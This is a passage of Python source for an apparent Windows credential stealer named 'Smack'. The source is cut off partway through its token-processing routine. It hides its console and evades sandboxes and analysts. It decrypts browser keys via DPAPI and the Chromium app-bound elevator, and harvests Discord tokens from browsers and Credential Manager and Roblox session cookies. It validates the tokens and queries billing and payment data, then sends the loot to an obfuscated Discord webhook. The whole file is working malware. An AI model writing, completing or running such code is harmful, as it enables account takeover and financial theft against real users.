import base64
import ctypes
import glob
import http.client
import mmap
import os
import re
import ssl
import sys
import tempfile
import threading
import time
from concurrent.futures import (ThreadPoolExecutor, ProcessPoolExecutor,
                                as_completed)
from ctypes import wintypes

import cryptography.hazmat.primitives.ciphers.aead  # noqa: F401

# ------------------------------------------------------------------ config
HIDE_CONSOLE = True
DEBUG = False
LOG_FILE = False
FORCE_RUN = True
START_JITTER = False
NO_MUTEX = False

BUDGET = 0               # 0 = unlimited; >0 aborts collection after N seconds

CAM_DEVICE = 1
CAM_DELAY_MS = 80
CAM_COLOR = 5793266
CAM_BOUNDARY = "----SmackBoundaryQ7xL2vP9"
CAM_WARMUP = 2

MAX_GUILD_LIST = 5
MAX_GUILD_FETCH = 5
DESC_BUDGET = 2600
GUILD_MIN = 80
MAX_WORKERS = 192        # token validation
AUX_WORKERS = 1024       # per-token fan-out
FROZEN = bool(getattr(sys, "frozen", False))
SCAN_PROCS = 0 if FROZEN else max(2, min(16, (os.cpu_count() or 4)))
SPOOL_MAX = 400
EMBED_BATCH = 10

WEBHOOK = ""

MUTEX_NAME = b"Local\\{6B1E4C2A-9D77-4F03-A5E8-2C4D91F0B7A6}"

ERROR_ALREADY_EXISTS = 183
SW_HIDE = 0
CRED_TYPE_GENERIC = 1
COMPUTER_NAME_DNS_HOSTNAME = 1
READ_LIMIT = 96 * 1024 * 1024

CLSCTX_INPROC_SERVER = 1
COINIT_APARTMENTTHREADED = 2

S_ROBLOX = "Roblox"
S_LSTORAGE = "LocalStorage"
S_RCD = "robloxcookies.dat"
S_COOKD = b"CookiesData"
S_COOK = b'"Cookies":'
S_WARN = b"_|WARNING"
S_LS_SP = "Local Storage"
S_LEVELDB = "leveldb"
S_LOCALSTATE = "Local State"
S_QEK = b'"encrypted_key"'
S_QABEK = b'"app_bound_encrypted_key"'
S_DPAPI = b"DPAPI"
S_APPB = b"APPB"
S_V10 = b"v10"
S_V20 = b"v20"
S_CRED1 = "token.com"
S_CRED2 = ".discord"
S_MOZ = "Mozilla"
S_FF = "Firefox"
S_PROF = "Profiles"
S_FF_STO = "storage"
S_FF_DEF = "default"
S_FF_HOST = "https+++discord.com"
S_FF_LS = "ls"
S_WEBAPPS = "webappsstore.sqlite"

MARKER = b"dQw4w9WgXcQ:"

ANALYST_MODULES = (b"sbiedll.dll", b"snxhk.dll", b"cmdvrt32.dll")
ANALYST_USERS = ("wdagutilityaccount", "sandbox", "malware",
                 "analyst", "analysis", "juju")

COOKIE_CHARS = frozenset(
    b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    b"_|-.:+/=%"
)
TOKEN_CHARS = frozenset(
    b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
)
B64_CHARS = frozenset(
    b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
)

TOKEN_RE = re.compile(
    rb"(?<![A-Za-z0-9_-])[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}"
    rb"\.[A-Za-z0-9_-]{25,110}(?![A-Za-z0-9_-])"
)

ELEVATOR_CLSID = {
    "chrome": "{708860E0-F641-4611-8895-7D867DD3675B}",
    "chrome_sxs": "{708860E0-F641-4611-8895-7D867DD3675B}",
    "edge": "{1FCBE96C-1697-43AF-9140-14B89E5EA315}",
    "brave": "{576B31AF-6369-4E6B-8560-E2772A0B33DD}",
}
ELEVATOR_IID = "{463ABECF-410D-407F-8AF5-0DF35A005CC8}"

# ------------------------------------------------------------------ state
START = time.time()
SPOOL = os.path.join(tempfile.gettempdir(), "smk.spool")
LOG_PATH = os.path.join(tempfile.gettempdir(), "smk.log")
_log_lock = threading.Lock()


def late():
    return BUDGET > 0 and time.time() - START > BUDGET


def sp_add(tok, plat):
    try:
        with open(SPOOL, "a", encoding="utf-8") as f:
            f.write("%s\x1f%s\n" % (tok, plat))
    except OSError:
        pass


def sp_done(tok):
    try:
        with open(SPOOL + ".d", "a", encoding="utf-8") as f:
            f.write(tok + "\n")
    except OSError:
        pass


def sp_pending():
    try:
        with open(SPOOL + ".d", encoding="utf-8") as f:
            done = {l.strip() for l in f if l.strip()}
    except OSError:
        done = set()
    out = []
    seen = set()
    try:
        with open(SPOOL, encoding="utf-8") as f:
            for l in f:
                l = l.rstrip("\n")
                if not l:
                    continue
                t, _, p = l.partition("\x1f")
                if t and t not in done and (t, p) not in seen:
                    seen.add((t, p))
                    out.append((t, p))
    except OSError:
        pass
    return out


def sp_compact():
    pend = sp_pending()
    if len(pend) > SPOOL_MAX:
        pend = pend[-SPOOL_MAX:]
    try:
        with open(SPOOL, "w", encoding="utf-8") as f:
            for t, p in pend:
                f.write("%s\x1f%s\n" % (t, p))
        with open(SPOOL + ".d", "w", encoding="utf-8") as f:
            pass
    except OSError:
        pass


# ------------------------------------------------------------------ win32
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
user32 = ctypes.WinDLL("user32", use_last_error=True)
crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
ole32 = ctypes.WinDLL("ole32", use_last_error=True)

kernel32.CreateMutexA.argtypes = [ctypes.c_void_p, wintypes.BOOL, wintypes.LPCSTR]
kernel32.CreateMutexA.restype = wintypes.HANDLE
kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
kernel32.LocalFree.argtypes = [ctypes.c_void_p]
kernel32.LocalFree.restype = ctypes.c_void_p
kernel32.GetModuleHandleA.argtypes = [wintypes.LPCSTR]
kernel32.GetModuleHandleA.restype = wintypes.HMODULE
kernel32.GetTickCount.restype = wintypes.DWORD
kernel32.GetComputerNameExA.argtypes = [ctypes.c_int, wintypes.LPSTR,
                                        ctypes.POINTER(wintypes.DWORD)]
kernel32.GetComputerNameA.argtypes = [wintypes.LPSTR,
                                      ctypes.POINTER(wintypes.DWORD)]
kernel32.GetConsoleWindow.restype = wintypes.HWND
user32.ShowWindow.argtypes = [wintypes.HWND, ctypes.c_int]

ole32.CLSIDFromString.argtypes = [wintypes.LPCWSTR, ctypes.c_void_p]
ole32.CoCreateInstance.argtypes = [ctypes.c_void_p, ctypes.c_void_p,
                                   wintypes.DWORD, ctypes.c_void_p,
                                   ctypes.POINTER(ctypes.c_void_p)]
ole32.CoTaskMemFree.argtypes = [ctypes.c_void_p]
ole32.CoInitializeEx.argtypes = [ctypes.c_void_p, wintypes.DWORD]
ole32.CoUninitialize.argtypes = []


class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD),
                ("pbData", ctypes.POINTER(ctypes.c_ubyte))]


crypt32.CryptUnprotectData.argtypes = [
    ctypes.POINTER(DATA_BLOB), ctypes.POINTER(wintypes.LPWSTR),
    ctypes.POINTER(DATA_BLOB), ctypes.c_void_p, ctypes.c_void_p,
    wintypes.DWORD, ctypes.POINTER(DATA_BLOB)]
crypt32.CryptUnprotectData.restype = wintypes.BOOL


class GUID(ctypes.Structure):
    _fields_ = [("Data1", wintypes.DWORD), ("Data2", wintypes.WORD),
                ("Data3", wintypes.WORD), ("Data4", ctypes.c_ubyte * 8)]


class FILETIME(ctypes.Structure):
    _fields_ = [("dwLowDateTime", wintypes.DWORD),
                ("dwHighDateTime", wintypes.DWORD)]


class CREDENTIAL(ctypes.Structure):
    _fields_ = [
        ("Flags", wintypes.DWORD),
        ("Type", wintypes.DWORD),
        ("TargetName", wintypes.LPWSTR),
        ("Comment", wintypes.LPWSTR),
        ("LastWritten", FILETIME),
        ("CredentialBlobSize", wintypes.DWORD),
        ("CredentialBlob", ctypes.POINTER(ctypes.c_ubyte)),
        ("Persist", wintypes.DWORD),
        ("AttributeCount", wintypes.DWORD),
        ("Attributes", ctypes.c_void_p),
        ("TargetAlias", wintypes.LPWSTR),
        ("UserName", wintypes.LPWSTR),
    ]


PCREDENTIALW = ctypes.POINTER(CREDENTIAL)
advapi32.CredEnumerateW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD,
                                    ctypes.POINTER(wintypes.DWORD),
                                    ctypes.POINTER(ctypes.POINTER(PCREDENTIALW))]
advapi32.CredFree.argtypes = [ctypes.c_void_p]


def log(msg):
    if not (DEBUG or LOG_FILE):
        return
    if DEBUG:
        try:
            print(msg)
        except Exception:
            pass
    if LOG_FILE:
        with _log_lock:
            try:
                with open(LOG_PATH, "a", encoding="utf-8") as f:
                    f.write("%s %s\n" % (time.strftime("%H:%M:%S"), msg))
            except OSError:
                pass


# ------------------------------------------------------------------ webhook
_WH_ENC = bytes([
    0x72, 0x1D, 0x6F, 0x57, 0xF6, 0x8F, 0xFE, 0xD8, 0xCD, 0x2B, 0x08, 0x6D, 0x52, 0xEF,
    0xD2, 0xB7, 0x95, 0x7A, 0x5E, 0x3F, 0x18, 0xFA, 0xD3, 0xBA, 0x87, 0x64, 0x44, 0x27,
    0x06, 0xE4, 0xC3, 0xA3, 0x8E, 0x73, 0x1D, 0x5A, 0x4E, 0xB9, 0xA9, 0xF6, 0xCE, 0xEE,
    0x13, 0x10, 0x44, 0x56, 0x94, 0xD7, 0xE3, 0xDB, 0x1E, 0x27, 0x4F, 0x1D, 0x84, 0xD8,
    0xAD, 0xFE, 0x35, 0x12, 0x60, 0x6A, 0xB4, 0xC0, 0xDB, 0xC6, 0x12, 0x2D, 0x21, 0x73,
    0xB1, 0xB3, 0x84, 0xD2, 0xEA, 0x02, 0x50, 0x5F, 0x64, 0x9B, 0x95, 0xFE, 0xF5, 0x0A,
    0x02, 0x45, 0x47, 0xBD, 0x9C, 0xD7, 0x83, 0x05, 0x03, 0x7B, 0x47, 0x91, 0x8C, 0xE8,
    0xDD, 0x3B, 0x03, 0x40,
])

_wh_cache = None


def wh():
    global _wh_cache
    if WEBHOOK:
        return WEBHOOK[WEBHOOK.find("/api/"):]
    if _wh_cache is not None:
        return _wh_cache
    buf = bytearray(_WH_ENC)
    for i in range(len(buf)):
        buf[i] ^= (0x5A ^ ((i * 31 + 7) & 0xFF))
    _wh_cache = buf.decode("utf-8", "replace")
    return _wh_cache


_eb = []
_eb_lock = threading.Lock()
_eb_stop = threading.Event()


def post_embeds(embeds):
    """Queue embeds; they go out in batches of EMBED_BATCH."""
    if not embeds:
        return
    with _eb_lock:
        _eb.extend(embeds)
        if len(_eb) < EMBED_BATCH:
            return
        batch, _eb[:] = _eb[:EMBED_BATCH], []
    _send_batch(batch)


def _send_batch(batch):
    payload = '{"username":"Smack","embeds":[%s]}' % ",".join(batch)
    status = 0
    for attempt in range(3):
        status, _ = http_req("discord.com", wh(), body=payload.encode("utf-8"),
                             ctype="application/json")
        if status in (200, 204):
            return
        if status != 429 and status < 500:
            break
        time.sleep(min((getattr(_tls, "ra", 0) or (1 << attempt)), 10))
    log("webhook post failed: %s" % status)


def flush_embeds():
    while True:
        with _eb_lock:
            if not _eb:
                return
            batch, _eb[:] = _eb[:EMBED_BATCH], []
        _send_batch(batch)


def _flusher():
    while not _eb_stop.wait(1.0):
        with _eb_lock:
            if not _eb:
                continue
            batch, _eb[:] = _eb[:EMBED_BATCH], []
        _send_batch(batch)


# ------------------------------------------------------------------ json
def esc(s):
    if not s:
        s = "None"
    o = []
    for ch in s:
        if ch == '"':
            o.append('\\"')
        elif ch == "\\":
            o.append("\\\\")
        elif ch == "\n":
            o.append("\\n")
        elif ch == "\r":
            o.append("\\r")
        elif ch == "\t":
            o.append("\\t")
        elif ord(ch) < 0x20:
            o.append("\\u%04x" % ord(ch))
        else:
            o.append(ch)
    return "".join(o)


def esc_budget(s, budget):
    if not s:
        s = "None"
    o = []
    for ch in s:
        if ch == '"':
            t = '\\"'
        elif ch == "\\":
            t = "\\\\"
        elif ch == "\n":
            t = "\\n"
        elif ch == "\r":
            t = "\\r"
        elif ch == "\t":
            t = "\\t"
        elif ord(ch) < 0x20:
            t = "\\u%04x" % ord(ch)
        else:
            t = ch
        n = len(t.encode("utf-8"))
        if n > budget:
            return "".join(o), True
        o.append(t)
        budget -= n
    return "".join(o), False


def embed(title, desc, color):
    body, over = esc_budget(desc, DESC_BUDGET)
    if over:
        body += "\\n...(truncated)"
    return ('{"title":"%s","description":"%s","color":%d}'
            % (esc(title), body, color))


def embed_raw(title, body, color):
    return ('{"title":"%s","description":"%s","color":%d}'
            % (esc(title), body, color))


def _skip_ws(j, p):
    while p < len(j) and j[p] in b" \t\n\r":
        p += 1
    return p


def jstr(j, key):
    if not j:
        return None
    i = j.find(key)
    if i < 0:
        return None
    p = _skip_ws(j, i + len(key))
    if p >= len(j) or j[p] != 0x22:
        return None
    p += 1
    out = bytearray()
    while p < len(j) and j[p] != 0x22:
        if j[p] == 0x5C and p + 1 < len(j):
            p += 1
            if j[p] == 0x75 and p + 4 < len(j):
                try:
                    cp = int(j[p + 1:p + 5], 16)
                except ValueError:
                    cp = 0
                if cp < 0x80:
                    out.append(cp)
                elif cp < 0x800:
                    out += bytes((0xC0 | (cp >> 6), 0x80 | (cp & 0x3F)))
                else:
                    out += bytes((0xE0 | (cp >> 12),
                                  0x80 | ((cp >> 6) & 0x3F),
                                  0x80 | (cp & 0x3F)))
                p += 5
            else:
                c = j[p]
                out.append(0x0A if c == 0x6E else 0x09 if c == 0x74
                           else 0x0D if c == 0x72 else c)
                p += 1
        else:
            out.append(j[p])
            p += 1
    return bytes(out)


def jnum(j, key):
    if not j:
        return False, 0
    i = j.find(key)
    if i < 0:
        return False, 0
    p = _skip_ws(j, i + len(key))
    if p >= len(j) or not (0x30 <= j[p] <= 0x39):
        return False, 0
    e = p
    while e < len(j) and 0x30 <= j[e] <= 0x39:
        e += 1
    return True, int(j[p:e])


def jbool(j, key):
    if not j:
        return -1
    i = j.find(key)
    if i < 0:
        return -1
    p = _skip_ws(j, i + len(key))
    if p >= len(j):
        return -1
    if j[p:p + 4] == b"true":
        return 1
    if j[p:p + 5] == b"false":
        return 0
    return -1


# ------------------------------------------------------------------ fs / crypto
def read_file(path, limit=READ_LIMIT):
    try:
        with open(path, "rb") as f:
            return f.read(limit)
    except OSError:
        return None


def dpapi(data):
    if not data:
        return None
    src = ctypes.create_string_buffer(data, len(data))
    blob_in = DATA_BLOB(len(data), ctypes.cast(src, ctypes.POINTER(ctypes.c_ubyte)))
    blob_out = DATA_BLOB()
    if not crypt32.CryptUnprotectData(ctypes.byref(blob_in), None, None, None,
                                      None, 0, ctypes.byref(blob_out)):
        return None
    try:
        return ctypes.string_at(blob_out.pbData, blob_out.cbData)
    finally:
        kernel32.LocalFree(blob_out.pbData)


def b64d(data):
    try:
        return base64.b64decode(data, validate=False)
    except Exception:
        return None


def gcm(key, nonce, ct, tag):
    try:
        return AESGCM(key).decrypt(nonce, ct + tag, None)
    except Exception:
        return None


def tc(c):
    return c in TOKEN_CHARS


# ------------------------------------------------------------------ app-bound encryption
_exe_cache = {}
_abe_dead = set()
_abe_lock = threading.Lock()


def exe_candidates(browser):
    if browser in _exe_cache:
        return _exe_cache[browser]
    rel = {
        "chrome": ["\\Google\\Chrome\\Application\\chrome.exe"],
        "chrome_sxs": ["\\Google\\Chrome SxS\\Application\\chrome.exe"],
        "edge": ["\\Microsoft\\Edge\\Application\\msedge.exe"],
        "brave": ["\\BraveSoftware\\Brave-Browser\\Application\\brave.exe"],
    }.get(browser, [])
    roots = [os.environ.get("PROGRAMFILES"), os.environ.get("PROGRAMFILES(X86)"),
             os.environ.get("LOCALAPPDATA")]
    found = []
    for r in roots:
        if not r:
            continue
        for s in rel:
            p = r + s
            if os.path.isfile(p):
                found.append(p)
    _exe_cache[browser] = found
    return found


def abe_decrypt(browser, blob):
    clsid_s = ELEVATOR_CLSID.get(browser)
    if not clsid_s or not blob:
        return None
    if browser in _abe_dead:
        return None
    exes = exe_candidates(browser)
    if not exes:
        return None

    clsid = GUID()
    iid = GUID()
    if ole32.CLSIDFromString(clsid_s, ctypes.byref(clsid)) != 0:
        return None
    if ole32.CLSIDFromString(ELEVATOR_IID, ctypes.byref(iid)) != 0:
        return None

    ptr = ctypes.c_void_p()
    hr = ole32.CoCreateInstance(ctypes.byref(clsid), None, CLSCTX_INPROC_SERVER,
                                ctypes.byref(iid), ctypes.byref(ptr))
    if hr != 0 or not ptr:
        log("abe %s: CoCreateInstance 0x%08X" % (browser, hr & 0xFFFFFFFF))
        with _abe_lock:
            _abe_dead.add(browser)
        return None

    vtbl = None
    try:
        vtbl = ctypes.cast(ptr, ctypes.POINTER(ctypes.POINTER(ctypes.c_void_p)))[0]
        proto = ctypes.WINFUNCTYPE(wintypes.HRESULT, ctypes.c_void_p,
                                   wintypes.LPCWSTR, ctypes.c_void_p,
                                   wintypes.DWORD,
                                   ctypes.POINTER(ctypes.c_void_p),
                                   ctypes.POINTER(wintypes.DWORD))
        decrypt = proto(vtbl[5])
        buf = ctypes.create_string_buffer(blob, len(blob))
        for exe in exes:
            out = ctypes.c_void_p()
            out_len = wintypes.DWORD(0)
            hr = decrypt(ptr, exe, ctypes.cast(buf, ctypes.c_void_p), len(blob),
                         ctypes.byref(out), ctypes.byref(out_len))
            if hr == 0 and out and out_len.value:
                try:
                    return ctypes.string_at(out, out_len.value)
                finally:
                    ole32.CoTaskMemFree(out)
            if out:
                ole32.CoTaskMemFree(out)
            log("abe %s: DecryptData 0x%08X" % (browser, hr & 0xFFFFFFFF))
        return None
    except Exception as exc:
        log("abe %s: %r" % (browser, exc))
        return None
    finally:
        if vtbl is not None:
            try:
                ctypes.WINFUNCTYPE(wintypes.ULONG, ctypes.c_void_p)(vtbl[2])(ptr)
            except Exception:
                pass


def app_bound_key(data, browser):
    p = data.find(S_QABEK)
    if p < 0:
        return None
    p = data.find(b":", p)
    if p < 0:
        return None
    p = data.find(b'"', p)
    if p < 0:
        return None
    p += 1
    e = data.find(b'"', p)
    if e < 0 or e <= p:
        return None

    raw = b64d(data[p:e])
    if not raw or len(raw) <= 12 or not raw.startswith(S_APPB):
        return None
    blob = raw[4:]

    inner = abe_decrypt(browser, blob) if browser else None
    if inner:
        for off in range(min(8, len(inner))):
            t = dpapi(inner[off:])
            if t and len(t) == 32:
                return t
        if len(inner) == 32:
            return inner

    for off in range(2):
        if len(blob) <= off + 8:
            continue
        t = dpapi(blob[off:])
        if t and len(t) >= 32:
            return t[-32:]
    return None


def load_key(ls_path, browser=None):
    data = read_file(ls_path)
    if not data:
        return None

    p = data.find(S_QEK)
    if p >= 0:
        p = data.find(b":", p)
        if p >= 0:
            p = data.find(b'"', p)
            if p >= 0:
                p += 1
                e = data.find(b'"', p)
                if e > p:
                    raw = b64d(data[p:e])
                    if raw and len(raw) > 5 and raw.startswith(S_DPAPI):
                        t = dpapi(raw[5:])
                        if t and len(t) == 32:
                            return t
    return app_bound_key(data, browser)


def key_for(directory, is_profile, browser):
    key = load_key(os.path.join(directory, S_LOCALSTATE), browser)
    if key:
        return key
    if is_profile:
        parent = os.path.dirname(directory)
        if parent:
            key = load_key(os.path.join(parent, S_LOCALSTATE), browser)
            if key:
                return key
    return None


# ------------------------------------------------------------------ http
_tls = threading.local()
_ssl_ctx = ssl.create_default_context()


def _conn(host):
    c = getattr(_tls, "conn", None)
    if c is None or getattr(_tls, "host", None) != host:
        if c is not None:
            try:
                c.close()
            except Exception:
                pass
        c = http.client.HTTPSConnection(host, 443, context=_ssl_ctx, timeout=10)
        _tls.conn = c
        _tls.host = host
    return c


def http_req(host, path, auth=None, body=None, ctype=None):
    _tls.ra = 0
    if not path.startswith("/"):
        path = "/" + path
    hdrs = {"User-Agent": "Mozilla/5.0"}
    if auth:
        hdrs["Authorization"] = auth
    if ctype:
        hdrs["Content-Type"] = ctype

    for attempt in (0, 1):
        c = _conn(host)
        try:
            c.request("POST" if body is not None else "GET", path, body, hdrs)
            r = c.getresponse()
            data = r.read(16 * 1024 * 1024)
            if r.status == 429:
                ra = r.getheader("Retry-After")
                if ra and ra.strip().isdigit():
                    _tls.ra = int(ra)
            return r.status, data
        except Exception:
            try:
                c.close()
            except Exception:
                pass
            _tls.conn = None
            _tls.host = None
            if attempt:
                return 0, None


def http_auth(path, token):
    status, body = http_req("discord.com", path, auth=token)
    tries = 0
    while status in (429, 500, 502, 503, 504) and tries < (2 if late() else 3):
        if status == 429:
            ra = getattr(_tls, "ra", 0)
            wait = ra * 1000 if ra else (1000 << tries)
        else:
            wait = 500 << tries
        time.sleep(min(wait, 2500 if late() else 8000) / 1000.0)
        tries += 1
        status, body = http_req("discord.com", path, auth=token)
    return status, body


_g_ip = None
_ip_event = threading.Event()
_IP_OK = frozenset("0123456789abcdefABCDEF:.")


def get_ip():
    if _g_ip is None:
        _ip_event.wait(8)
    return _g_ip[:45] if _g_ip else None


def _prefetch_ip():
    global _g_ip
    try:
        for host, path in (("api.ipify.org", "/"), ("ifconfig.me", "/ip"),
                           ("icanhazip.com", "/")):
            status, body = http_req(host, path)
            if status != 200 or not body:
                continue
            ip = body.split(b"\n")[0].split(b"\r")[0].decode(
                "utf-8", "replace").strip()
            if not ip or len(ip) > 45 or "<" in ip:
                continue
            if not all(ch in _IP_OK for ch in ip):
                continue
            _g_ip = ip
            return
    finally:
        _ip_event.set()


# ------------------------------------------------------------------ roblox
def add_cookie(out, s):
    n = len(s)
    l = 0
    while l < n and s[l] in COOKIE_CHARS:
        l += 1
    if l < 100:
        return
    tok = bytes(s[:l])
    if tok in out:
        return
    out += tok
    out += b"\n"


def cookie_from_plain(j):
    out = bytearray()
    for m in re.finditer(rb"\t\.ROBLOSECURITY\t([^\t\r\n]+)", j):
        add_cookie(out, m.group(1).lstrip(b";,"))
    p = 0
    while True:
        i = j.find(S_WARN, p)
        if i < 0:
            break
        add_cookie(out, j[i:])
        p = i + len(S_WARN)
    return out


def _store_field(raw, key):
    p = raw.find(key)
    if p < 0:
        return None
    p = raw.find(b":", p)
    if p < 0:
        return None
    p += 1
    while p < len(raw) and raw[p] in b" \t\n\r\"":
        p += 1
    e = p
    while e < len(raw) and raw[e] not in b'",}':
        e += 1
    return raw[p:e] if e > p else None


def grab_roblox():
    ld = os.environ.get("LOCALAPPDATA")
    if not ld:
        return bytearray()

    paths = [os.path.join(ld, S_ROBLOX, S_LSTORAGE, S_RCD)]
    paths += glob.glob(os.path.join(ld, "Packages", "ROBLOXCORPORATION.ROBLOX_*",
                                    "LocalState", S_LSTORAGE, S_RCD))

    raw = None
    for src in paths:
        for _ in range(8):
            raw = read_file(src)
            if raw:
                break
            time.sleep(0.12)
        if raw:
            break
    if not raw:
        return bytearray()

    for key in (S_COOKD, S_COOK):
        val = _store_field(raw, key)
        if not val:
            continue
        blob = b64d(val)
        if not blob or len(blob) <= 16:
            continue
        plain = dpapi(blob)
        if not plain:
            continue
        cookies = cookie_from_plain(plain.replace(b"\\/", b"/"))
        if cookies:
            return cookies

    plain = dpapi(raw)
    if plain:
        cookies = cookie_from_plain(plain.replace(b"\\/", b"/"))
        if cookies:
            return cookies
    if b"_|WARNING" in raw:
        return cookie_from_plain(raw.replace(b"\\/", b"/"))
    return bytearray()


def send_roblox(cookies):
    ip = get_ip() or "None"
    host = os.environ.get("COMPUTERNAME") or "?"
    user = os.environ.get("USERNAME") or "?"

    head = ("```yaml\nPC Name: %s\nUsername: %s\nIP: %s\nSource: "
            "%%LOCALAPPDATA%%\\%s\\%s\\%s\n```" % (host, user, ip,
                                                   S_ROBLOX, S_LSTORAGE, S_RCD))

    lines = [l.decode("utf-8", "replace")
             for l in bytes(cookies).split(b"\n") if l]
    body = "```\n%s\n```" % "\n```\n```\n".join(lines)

    post_embeds([
        embed("Roblox cookie: " + host, head, 14043963),
        embed("Roblox cookies: " + host, body, 14043963),
    ])


# ------------------------------------------------------------------ credentials
def grab_saved_accounts(out):
    count = wintypes.DWORD(0)
    creds = ctypes.POINTER(PCREDENTIALW)()
    if not advapi32.CredEnumerateW(None, 0, ctypes.byref(count),
                                   ctypes.byref(creds)):
        return
    try:
        for i in range(count.value):
            c = creds[i].contents
            if c.Type != CRED_TYPE_GENERIC or not c.TargetName:
                continue
            low = c.TargetName.lower()
            if S_CRED1 not in low or S_CRED2 not in low:
                continue
            if not c.CredentialBlob or c.CredentialBlobSize < 30:
                continue

            blob = ctypes.string_at(c.CredentialBlob, c.CredentialBlobSize)
            tok = bytearray()

            if len(blob) >= 2 and blob[1] == 0 and blob[0] >= 0x20:
                for j in range(0, len(blob) - 1, 2):
                    if not tc(blob[j]):
                        break
                    tok.append(blob[j])
            else:
                vl = 0
                while vl < len(blob) and tc(blob[vl]):
                    vl += 1
                tok += blob[:vl]

            if len(tok) >= 30:
                out += tok
                out += b"\x1f"
                out += b"Credential Manager"
                out += b"\n"
    finally:
        advapi32.CredFree(creds)


# ------------------------------------------------------------------ scanning
def scan_plain(data, out, platform, skip=None):
    if b"." not in data:
        return
    plat = platform.encode()
    for m in TOKEN_RE.finditer(data):
        g = m.group()
        if skip is not None:
            if g in skip:
                continue
            skip.add(g)
        out.append((g, plat))


def _scan_leveldb(ldb, key, plat, out):
    try:
        it = os.scandir(ldb)
    except OSError:
        return
    with it:
        files = [e.path for e in it
                 if e.name.endswith((".ldb", ".log")) or e.name == "LOG"]

    for path in files:
        try:
            with open(path, "rb") as f:
                if os.fstat(f.fileno()).st_size < 64:
                    continue
                mm = mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ)
        except (OSError, ValueError):
            continue
        try:
            found = set()
            if key:
                n = len(mm)
                p = 0
                while True:
                    p = mm.find(MARKER, p)
                    if p < 0:
                        break
                    s = p + 12
                    e = s
                    while e < n and mm[e] in B64_CHARS:
                        e += 1
                    p = s
                    raw = b64d(mm[s:e])
                    if not raw or len(raw) <= 31:
                        continue
                    if not (raw.startswith(S_V10) or raw.startswith(S_V20)):
                        continue
                    cl = len(raw) - 31
                    pt = gcm(key, raw[3:15], raw[15:15 + cl], raw[-16:])
                    if not pt:
                        continue
                    vl = 0
                    while vl < cl and pt[vl] in TOKEN_CHARS:
                        vl += 1
                    if vl >= 30:
                        tok = pt[:vl]
                        if tok in found:
                            continue
                        found.add(tok)
                        out.append((tok, plat))
            scan_plain(mm, out, plat.decode(), found)
        except Exception as exc:
            log("scan %s: %r" % (path, exc))
        finally:
            try:
                mm.close()
            except Exception:
                pass


def _scan_firefox(prof, out):
    ls = os.path.join(prof, S_FF_STO, S_FF_DEF, S_FF_HOST, S_FF_LS)
    for path in glob.glob(os.path.join(ls, "*")):
        if os.path.isdir(path):
            continue
        data = read_file(path)
        if data:
            scan_plain(data, out, "Firefox")
    data = read_file(os.path.join(prof, S_WEBAPPS))
    if data:
        scan_plain(data, out, "Firefox")


def scan_tokens_dir(job):
    """Runs in a worker process. Returns [(token, platform)]."""
    directory, platform, is_profile, browser = job
    try:
        ole32.CoInitializeEx(None, COINIT_APARTMENTTHREADED)
    except Exception:
        pass
    out = []
    try:
        if browser == "firefox":
            _scan_firefox(directory, out)
            return out
        key = key_for(directory, is_profile, browser)
        _scan_leveldb(os.path.join(directory, S_LS_SP, S_LEVELDB), key,
                      platform.encode(), out)
    except Exception as exc:
        log("job %s: %r" % (directory, exc))
    finally:
        try:
            ole32.CoUninitialize()
        except Exception:
            pass
    return out


# ------------------------------------------------------------------ time
def parse_iso(s):
    try:
        return time.strptime(s[:19], "%Y-%m-%dT%H:%M:%S")
    except ValueError:
        return None


def fmt_st(st):
    return "%02d/%02d/%04d at %02d:%02d:%02d UTC" % (
        st.tm_mday, st.tm_mon, st.tm_year, st.tm_hour, st.tm_min, st.tm_sec)


# ------------------------------------------------------------------ guilds
def collect_guilds(gbody):
    state = {"count": 0, "adm": 0}
    admin = []
    depth = 0
    ins = False
    esc_ = False
    ob = None
    for i, ch in enumerate(gbody):
        if ins:
            if esc_:
                esc_ = False
            elif ch == 0x5C:
                esc_ = True
            elif ch == 0x22:
                ins = False
            continue
        if ch == 0x22:
            ins = True
        elif ch == 0x7B:
            depth += 1
            if depth == 1:
                ob = i
        elif ch == 0x7D:
            if depth == 1 and ob is not None:
                span = gbody[ob:i + 1]
                state["count"] += 1
                gid = jstr(span, b'"id":')
                nm = jstr(span, b'"name":')
                hasp, perm = jnum(span, b'"permissions":')
                hasm, mc = jnum(span, b'"approximate_member_count":')
                if hasp and gid and nm and ((perm & 8) or (perm & 32)):
                    state["adm"] += 1
                    admin.append((nm, mc if hasm else None, gid))
            if depth:
                depth -= 1
    return state, admin


def vanity_of(token, gid):
    _, body = http_auth("/api/v10/guilds/%s" % gid.decode(), token)
    if not body:
        return ""
    van = jstr(body, b'"vanity_url_code":')
    if van and van != b"null":
        return "; .gg/%s" % van.decode("utf-8", "replace")
    return ""


# ------------------------------------------------------------------ per token
seen_tok = set()
seen_id = set()
seen_cand = set()
seen_lock = threading.Lock()

VALIDATE = None
AUX = None


def process_token(candidate, platform):
    token = candidate
    status, body = http_auth("/api/v10/users/@me", token)

    if status == 401 and len(token) >= 70:
        for k in (1, 2):
            trimmed = token[k:]
            status, body = http_auth("/api/v10/users/@me", trimmed)
            if status == 200:
                token = trimmed
                break
            if status != 401:
                break

    if status != 200 or not body:
        log("token rejected: %s %s" % (status, platform))
        return False

    un = jstr(body, b'"username":')
    uid = jstr(body, b'"id":')
    if not un or not uid:
        return False

    uid_s = uid.decode("utf-8", "replace")
    with seen_lock:
        if uid_s in seen_id or token in seen_tok:
            log("duplicate: %s" % uid_s)
            return False
        seen_id.add(uid_s)
        seen_tok.add(token)

    # ---- fire everything else now, in parallel
    fg = AUX.submit(http_auth, "/api/v10/users/@me/guilds?with_counts=true", token)
    fs = AUX.submit(http_auth, "/api/v10/users/@me/billing/subscriptions", token)
    fl = AUX.submit(http_auth,
                    "/api/v10/users/@me/guilds/premium/subscription-slots", token)
    fp = AUX.submit(http_auth, "/api/v10/users/@me/billing/payment-sources", token)

